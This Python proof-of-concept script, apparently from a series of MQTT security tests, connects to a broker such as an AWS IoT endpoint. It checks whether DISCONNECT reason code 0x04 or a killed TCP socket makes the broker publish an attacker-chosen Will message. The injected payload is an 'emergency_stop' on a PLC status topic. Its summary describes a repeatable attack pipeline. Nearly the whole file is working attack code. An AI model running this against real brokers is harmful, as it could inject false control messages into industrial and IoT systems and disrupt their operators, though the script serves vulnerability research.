#!/usr/bin/env python3
"""
PoC #8 -- DISCONNECT Reason Code 0x04 Triggers Will Publication (MQTT v5.0)

Vulnerability:
  MQTT v5.0 introduces DISCONNECT Reason Code 0x04 ("Disconnect with Will
  Message"), which tells the broker to publish the Will even though the
  client is sending a graceful DISCONNECT. This gives the attacker a
  clean, protocol-compliant way to trigger Will injection.

Test Design (3 phases):
  Phase A (Control): DISCONNECT 0x00 (Normal)  -> Will NOT published
  Phase B (TCP):     TCP socket kill            -> Will published?
  Phase C (Attack):  DISCONNECT 0x04 (With Will)-> Will published

  The three-way comparison shows all available Will trigger methods.

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
  python poc.py --host <endpoint>.iot.<region>.amazonaws.com --port 8883 --tls \
                --ca-cert AmazonRootCA1.pem --client-cert device.cert.pem \
                --client-key device.private.key

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    from paho.mqtt.reasoncodes import ReasonCode
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
WILL_TOPIC = "sensor/plc/status"
WILL_PAYLOAD = json.dumps({"status": "offline", "action": "emergency_stop"})


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def clean_retained(args, topic):
    c = make_client(args, "cleaner")
    connected = threading.Event()
    c.on_connect = lambda *a: connected.set()
    c.connect(args.host, args.port, clean_start=True)
    c.loop_start()
    connected.wait(timeout=10)
    time.sleep(0.5)
    c.publish(topic, b"", qos=1, retain=True)
    time.sleep(1)
    c.disconnect()
    c.loop_stop()
    time.sleep(0.5)


def run_disconnect_test(args, label, disconnect_rc):
    """Connect with Will, send DISCONNECT with given reason code, check if Will arrives."""
    banner(f"{label}: DISCONNECT Reason Code = 0x{disconnect_rc:02X}")

    clean_retained(args, WILL_TOPIC)

    received = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        if msg.payload and len(msg.payload) > 0:
            received.append({"payload": msg.payload.decode(), "time": ts()})
            evt.set()

    sub = make_client(args, f"monitor-{disconnect_rc:02x}")
    sub_connected = threading.Event()
    sub.on_connect = lambda *a: sub_connected.set()
    sub.on_message = on_msg
    sub.connect(args.host, args.port, clean_start=True)
    sub.loop_start()
    sub_connected.wait(timeout=10)
    time.sleep(0.5)
    sub.subscribe(WILL_TOPIC, qos=1)
    time.sleep(2)
    log(f"Subscriber ready on '{WILL_TOPIC}' (retained cleared)")

    att = make_client(args, f"attacker-{disconnect_rc:02x}")
    att.will_set(WILL_TOPIC, WILL_PAYLOAD, qos=1, retain=False)
    att_connected = threading.Event()
    att.on_connect = lambda *a: att_connected.set()
    att.connect(args.host, args.port, clean_start=True)
    att.loop_start()
    att_connected.wait(timeout=10)
    time.sleep(1)
    log("Attacker connected with Will")

    disc_props = Properties(PacketTypes.DISCONNECT)
    rc_obj = ReasonCode(PacketTypes.DISCONNECT, identifier=disconnect_rc)
    att.disconnect(reasoncode=rc_obj, properties=disc_props)
    att.loop_stop()
    log(f"Attacker sent DISCONNECT (rc=0x{disconnect_rc:02X})")

    got = evt.wait(timeout=12)
    sub.loop_stop()
    sub.disconnect()

    if got:
        log(f"Will received at {received[0]['time']}: '{received[0]['payload'][:60]}...'")
        return True
    else:
        log("No Will received (discarded by broker)")
        return False


def run_tcp_kill_test(args):
    """Connect with Will, kill TCP socket (no DISCONNECT), check if Will arrives."""
    banner("Phase B: TCP Socket Kill (no DISCONNECT packet)")

    clean_retained(args, WILL_TOPIC)

    received = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        if msg.payload and len(msg.payload) > 0:
            received.append({"payload": msg.payload.decode(), "time": ts()})
            evt.set()

    sub = make_client(args, "monitor-tcp")
    sub_connected = threading.Event()
    sub.on_connect = lambda *a: sub_connected.set()
    sub.on_message = on_msg
    sub.connect(args.host, args.port, clean_start=True)
    sub.loop_start()
    sub_connected.wait(timeout=10)
    time.sleep(0.5)
    sub.subscribe(WILL_TOPIC, qos=1)
    time.sleep(2)
    log(f"Subscriber ready on '{WILL_TOPIC}' (retained cleared)")

    att = make_client(args, "attacker-tcp")
    att.will_set(WILL_TOPIC, WILL_PAYLOAD, qos=1, retain=False)
    att_connected = threading.Event()
    att.on_connect = lambda *a: att_connected.set()
    att.connect(args.host, args.port, clean_start=True, keepalive=5)
    att.loop_start()
    att_connected.wait(timeout=10)
    time.sleep(1)
    log("Attacker connected with Will (keepalive=5s)")

    log("Killing TCP socket (no DISCONNECT sent)...")
    try:
        att._sock.close()
    except Exception:
        pass
    att.loop_stop()
    kill_time = ts()
    log(f"TCP socket closed at {kill_time}")

    got = evt.wait(timeout=20)
    sub.loop_stop()
    sub.disconnect()

    if got:
        log(f"Will received at {received[0]['time']}: '{received[0]['payload'][:60]}...'")
        return True
    else:
        log("No Will received after 20 seconds")
        return False


def main():
    parser = argparse.ArgumentParser(
        description="PoC #8 -- DISCONNECT Reason Code 0x04 Will Trigger")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #8 -- DISCONNECT Reason Code 0x04 Will Trigger")
    log(f"Target: {args.host}:{args.port} (TLS={args.tls})")

    # Phase A: Control (0x00)
    will_00 = run_disconnect_test(args, "Phase A (Control -- Normal Disconnect)", 0x00)
    time.sleep(3)

    # Phase B: TCP kill
    will_tcp = run_tcp_kill_test(args)
    time.sleep(3)

    # Phase C: Attack (0x04)
    will_04 = run_disconnect_test(args, "Phase C (Attack -- Disconnect With Will)", 0x04)

    # Summary
    banner("SUMMARY")
    pass_control = not will_00
    pass_tcp = will_tcp
    pass_attack = will_04

    log(f"Phase A - DISCONNECT 0x00 (Normal):  Will {'published' if will_00 else 'discarded'} "
        f"{'[PASS]' if pass_control else '[FAIL]'}")
    log(f"Phase B - TCP socket kill:           Will {'published' if will_tcp else 'discarded'} "
        f"{'[PASS]' if pass_tcp else '[FAIL -- not triggered]'}")
    log(f"Phase C - DISCONNECT 0x04 (Attack):  Will {'published' if will_04 else 'discarded'} "
        f"{'[PASS]' if pass_attack else '[FAIL]'}")
    log("")

    if pass_control and pass_attack:
        log("[VULNERABILITY CONFIRMED]")
        log("")
        log("DISCONNECT Reason Code 0x04 reliably triggers Will publication.")
        log("This gives attackers a clean, protocol-compliant attack vector:")
        log("  1. CONNECT with malicious Will (any topic, any payload)")
        log("  2. DISCONNECT with rc=0x04")
        log("  3. Will published immediately")
        log("  4. Repeatable: attacker can do this in a tight loop")
        log("")
        if pass_tcp:
            log("TCP disconnect also triggers Will on this platform.")
            log("0x04 provides an additional protocol-compliant trigger method")
            log("that looks legitimate in logs and does not require raw socket access.")
        else:
            log("TCP disconnect does NOT trigger Will on this platform.")
            log("0x04 is the ONLY reliable fast method to trigger Will publication.")
        log("")
        log("Combined with Will + Retain + Max Expiry (PoC #03/#07),")
        log("this creates a reliable one-shot attack pipeline.")
    elif pass_attack and not pass_control:
        log("[PARTIAL] 0x04 triggers Will, but 0x00 also triggers (unexpected)")
    elif not pass_attack and pass_control:
        log("[NOT VULNERABLE] 0x04 does NOT trigger Will on this platform")
    else:
        log("[INCONCLUSIVE] Neither code triggered Will publication")

    return 0 if (pass_control and pass_attack) else 1


if __name__ == "__main__":
    sys.exit(main())
